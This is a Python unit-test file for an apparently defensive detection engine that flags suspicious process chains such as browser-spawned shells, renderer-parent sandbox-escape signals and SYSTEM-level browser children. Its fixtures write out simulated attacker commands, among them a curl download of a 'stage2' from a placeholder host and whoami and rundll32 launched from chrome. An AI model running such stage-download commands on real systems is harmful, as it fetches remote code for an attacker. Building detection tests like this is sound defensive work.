"""Tests for Module C — Configurable Detection Engine."""
from __future__ import annotations

import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest

from src.detection import evaluate_detections, is_meaningful_guid, load_detection_rules, time_near
from src.telemetry import ProcessEvent, load_telemetry_file

REPO_ROOT = Path(__file__).resolve().parent.parent
RULES_PATH = REPO_ROOT / "config" / "detection_rules.json"
FIXTURES_DIR = REPO_ROOT / "fixtures"


class DetectionEngineTests(unittest.TestCase):
    def setUp(self) -> None:
        self.rules_cfg = load_detection_rules(RULES_PATH)

    def _make_event(
        self,
        image: str = r"C:\Windows\System32\cmd.exe",
        parent_image: str = r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        cmd: str = "cmd.exe /c echo test",
        parent_cmd: str = r'"C:\Program Files\Google\Chrome\Application\chrome.exe"',
        guid: str = "{A}",
        parent_guid: str = "{ROOT}",
        ts: str = "2026-09-02T12:00:00Z",
        user: str = r"LAB\Analyst",
        il: str = "Medium",
        computer: str = "LAB-HOST",
    ) -> ProcessEvent:
        return ProcessEvent(
            event_id=1,
            timestamp_utc=ts,
            computer=computer,
            image=image,
            parent_image=parent_image,
            command_line=cmd,
            parent_command_line=parent_cmd,
            process_guid=guid,
            parent_process_guid=parent_guid,
            user=user,
            integrity_level=il,
        )

    def test_benign_events_produce_zero_alerts(self) -> None:
        benign = [
            self._make_event(
                image=r"C:\Windows\System32\notepad.exe",
                parent_image=r"C:\Windows\explorer.exe",
            ),
            self._make_event(
                image=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                cmd="chrome.exe --type=renderer",
                parent_cmd="chrome.exe",
                il="Untrusted",
            ),
            self._make_event(
                image=r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe",
                user=r"NT AUTHORITY\SYSTEM",
                il="System",
            ),
        ]
        self.assertEqual(evaluate_detections(benign, self.rules_cfg), [])

    def test_browser_shell_and_descendant_guid_correlation(self) -> None:
        shell = self._make_event(guid="{SHELL-1}", ts="2026-09-02T12:00:00Z")
        downloader = self._make_event(
            image=r"C:\Windows\System32\curl.exe",
            parent_image=r"C:\Windows\System32\cmd.exe",
            cmd="curl.exe https://example.invalid/stage2",
            guid="{CURL-1}",
            parent_guid="{SHELL-1}",
            ts="2026-09-02T12:00:15Z",
        )
        findings = evaluate_detections([shell, downloader], self.rules_cfg)
        bm001 = [f for f in findings if f.rule_id == "BM-DET-001"]
        self.assertEqual(len(bm001), 1)
        self.assertEqual(bm001[0].confidence, "high")
        self.assertIn("{CURL-1}", bm001[0].correlated_guids)
        self.assertTrue(len(bm001[0].blind_spots) > 0)
        self.assertTrue(len(bm001[0].investigation_steps) > 0)
        self.assertFalse(bm001[0].cve_exploitation_proven)

    def test_null_guid_and_cross_host_events_do_not_falsely_correlate(self) -> None:
        zero_guid = "{00000000-0000-0000-0000-000000000000}"
        self.assertFalse(is_meaningful_guid(zero_guid))
        self.assertFalse(is_meaningful_guid(""))
        self.assertTrue(is_meaningful_guid("{20000000-0000-0000-0000-000000000030}"))

        shell_zero = self._make_event(guid=zero_guid, ts="2026-09-02T12:00:00Z")
        unrelated_curl_zero = self._make_event(
            image=r"C:\Windows\System32\curl.exe",
            parent_image=r"C:\Windows\System32\cmd.exe",
            cmd="curl.exe https://example.invalid/unrelated",
            guid="{CURL-Z}",
            parent_guid=zero_guid,
            ts="2026-09-02T12:00:05Z",
        )
        res_zero = [f for f in evaluate_detections([shell_zero, unrelated_curl_zero], self.rules_cfg) if f.rule_id == "BM-DET-001"]
        self.assertEqual(res_zero[0].confidence, "medium")
        self.assertNotIn("{CURL-Z}", res_zero[0].correlated_guids)

        shell_host_a = self._make_event(guid="{SAME-GUID}", computer="HOST-A", ts="2026-09-02T12:00:00Z")
        curl_host_b = self._make_event(
            image=r"C:\Windows\System32\curl.exe",
            parent_image=r"C:\Windows\System32\cmd.exe",
            cmd="curl.exe https://example.invalid/other-host",
            guid="{CURL-B}",
            parent_guid="{SAME-GUID}",
            computer="HOST-B",
            ts="2026-09-02T12:00:05Z",
        )
        res_cross = [f for f in evaluate_detections([shell_host_a, curl_host_b], self.rules_cfg) if f.rule_id == "BM-DET-001"]
        self.assertEqual(res_cross[0].confidence, "medium")
        self.assertNotIn("{CURL-B}", res_cross[0].correlated_guids)

    def test_time_near_rejects_reverse_or_expired_timestamps(self) -> None:
        parent = self._make_event(ts="2026-09-02T12:05:00Z")
        earlier = self._make_event(ts="2026-09-02T12:04:59Z")
        too_late = self._make_event(ts="2026-09-02T12:10:01Z")
        within = self._make_event(ts="2026-09-02T12:06:30Z")
        self.assertFalse(time_near(parent, earlier, max_seconds=120))
        self.assertFalse(time_near(parent, too_late, max_seconds=120))
        self.assertTrue(time_near(parent, within, max_seconds=120))

    def test_renderer_parent_sandbox_escape_signal(self) -> None:
        ev = self._make_event(
            image=r"C:\Windows\System32\whoami.exe",
            cmd="whoami.exe",
            parent_cmd=r'"chrome.exe" --type=renderer --lang=en-US',
        )
        findings = evaluate_detections([ev], self.rules_cfg)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("BM-DET-003", rule_ids)

    def test_elevated_system_browser_child_rule(self) -> None:
        ev = self._make_event(
            image=r"C:\Windows\System32\rundll32.exe",
            user=r"NT AUTHORITY\SYSTEM",
            il="System",
        )
        findings = evaluate_detections([ev], self.rules_cfg)
        bm004 = [f for f in findings if f.rule_id == "BM-DET-004"]
        self.assertEqual(len(bm004), 1)
        self.assertEqual(bm004[0].severity, "critical")

    def test_synthetic_json_and_xml_fixtures_end_to_end(self) -> None:
        json_events = load_telemetry_file(FIXTURES_DIR / "synthetic_events.json")
        xml_events = load_telemetry_file(FIXTURES_DIR / "synthetic_events.xml")
        findings = evaluate_detections(json_events + xml_events, self.rules_cfg)
        triggered_rules = {f.rule_id for f in findings}
        self.assertEqual(triggered_rules, {"BM-DET-001", "BM-DET-002", "BM-DET-003", "BM-DET-004"})

    def test_invalid_rule_schema_and_window_rejected(self) -> None:
        with TemporaryDirectory() as tmp:
            bad_cfg = Path(tmp) / "bad_rules.json"
            bad_cfg.write_text(
                json.dumps({"rules": [{"id": "X1", "name": "Bad", "severity": "extreme", "confidence": "high"}]}),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                load_detection_rules(bad_cfg)

            bad_win = Path(tmp) / "bad_window.json"
            bad_win.write_text(
                json.dumps({"correlation_window_seconds": -5, "rules": []}),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                load_detection_rules(bad_win)


if __name__ == "__main__":
    unittest.main()
